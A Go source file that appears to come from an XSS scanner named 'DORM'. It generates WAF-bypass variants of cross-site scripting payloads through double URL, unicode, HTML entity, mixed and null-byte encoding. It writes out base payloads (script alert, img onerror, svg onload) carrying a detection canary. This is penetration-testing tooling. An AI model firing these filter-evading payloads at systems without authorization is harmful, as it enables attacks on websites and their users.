package xssengine

import (
	"DORM/bypassers"
	"DORM/models"
	"fmt"
	"strings"
)

// ============================================================
//  ENCODING BYPASS ENGINE — Multi-layer encoding transforms
//  Double URL · Unicode · HTML Entity · Mixed · Null Byte
// ============================================================

// EncodePayload applies various encoding transformations to a payload
// to bypass WAF/filter mechanisms. pol is the scan's policy: the
// Double URL and Null Byte variants are added only when it turns them on.
func EncodePayload(payload string, pol models.Policy) []string {
	var results []string

	// Original
	results = append(results, payload)

	// Double URL encoding — "UEP" toggle in the WAF Bypass sidebar
	if pol.DoubleURL {
		results = append(results, bypassers.DoubleURLEncode(payload))
	}

	// Unicode escape sequences
	results = append(results, UnicodeEscape(payload))

	// HTML entity encoding (decimal)
	results = append(results, HTMLEntityEncode(payload))

	// HTML entity encoding (hex)
	results = append(results, HTMLEntityHexEncode(payload))

	// Mixed encoding (partial encode)
	results = append(results, MixedEncode(payload))

	// Null byte prefix/suffix — "Null-Byte Injection" toggle in the WAF Bypass sidebar
	if pol.NullByte {
		results = append(results, "%00"+payload)
		results = append(results, bypassers.InjectNullByte(payload))
	}

	return results
}

// UnicodeEscape converts critical characters to unicode escape sequences.
func UnicodeEscape(s string) string {
	var sb strings.Builder
	for _, r := range s {
		switch r {
		case '<':
			sb.WriteString(`\u003c`)
		case '>':
			sb.WriteString(`\u003e`)
		case '"':
			sb.WriteString(`\u0022`)
		case '\'':
			sb.WriteString(`\u0027`)
		case '(':
			sb.WriteString(`\u0028`)
		case ')':
			sb.WriteString(`\u0029`)
		case '/':
			sb.WriteString(`\u002f`)
		default:
			sb.WriteRune(r)
		}
	}
	return sb.String()
}

// HTMLEntityEncode converts critical characters to HTML decimal entities.
func HTMLEntityEncode(s string) string {
	var sb strings.Builder
	for _, r := range s {
		switch r {
		case '<':
			sb.WriteString("&#60;")
		case '>':
			sb.WriteString("&#62;")
		case '"':
			sb.WriteString("&#34;")
		case '\'':
			sb.WriteString("&#39;")
		case '(':
			sb.WriteString("&#40;")
		case ')':
			sb.WriteString("&#41;")
		default:
			sb.WriteRune(r)
		}
	}
	return sb.String()
}

// HTMLEntityHexEncode converts critical characters to HTML hex entities.
func HTMLEntityHexEncode(s string) string {
	var sb strings.Builder
	for _, r := range s {
		switch r {
		case '<':
			sb.WriteString("&#x3c;")
		case '>':
			sb.WriteString("&#x3e;")
		case '"':
			sb.WriteString("&#x22;")
		case '\'':
			sb.WriteString("&#x27;")
		case '(':
			sb.WriteString("&#x28;")
		case ')':
			sb.WriteString("&#x29;")
		default:
			sb.WriteRune(r)
		}
	}
	return sb.String()
}

// MixedEncode partially encodes the payload — only the tag delimiters
// to slip through basic filters.
func MixedEncode(s string) string {
	r := strings.NewReplacer(
		"<", "%3C",
		">", "%3E",
		"script", "scr%69pt",
		"alert", "al%65rt",
		"onerror", "on%65rror",
		"onload", "on%6Coad",
	)
	return r.Replace(s)
}

// EncodingBasePayloads are the payloads GenerateEncodedPayloads encodes.
// An encoded variant proves XSS only if the server decoded it and one of
// these came back as is.
func EncodingBasePayloads(canary string) []string {
	return []string{
		fmt.Sprintf(`<script>alert('%s')</script>`, canary),
		fmt.Sprintf(`"><img src=x onerror=alert('%s')>`, canary),
		fmt.Sprintf(`"><svg onload=alert('%s')>`, canary),
	}
}

// GenerateEncodedPayloads takes a canary and generates encoding-bypassed payloads.
func GenerateEncodedPayloads(canary string, pol models.Policy) []string {
	var allEncoded []string
	for _, p := range EncodingBasePayloads(canary) {
		allEncoded = append(allEncoded, EncodePayload(p, pol)...)
	}
	return allEncoded
}
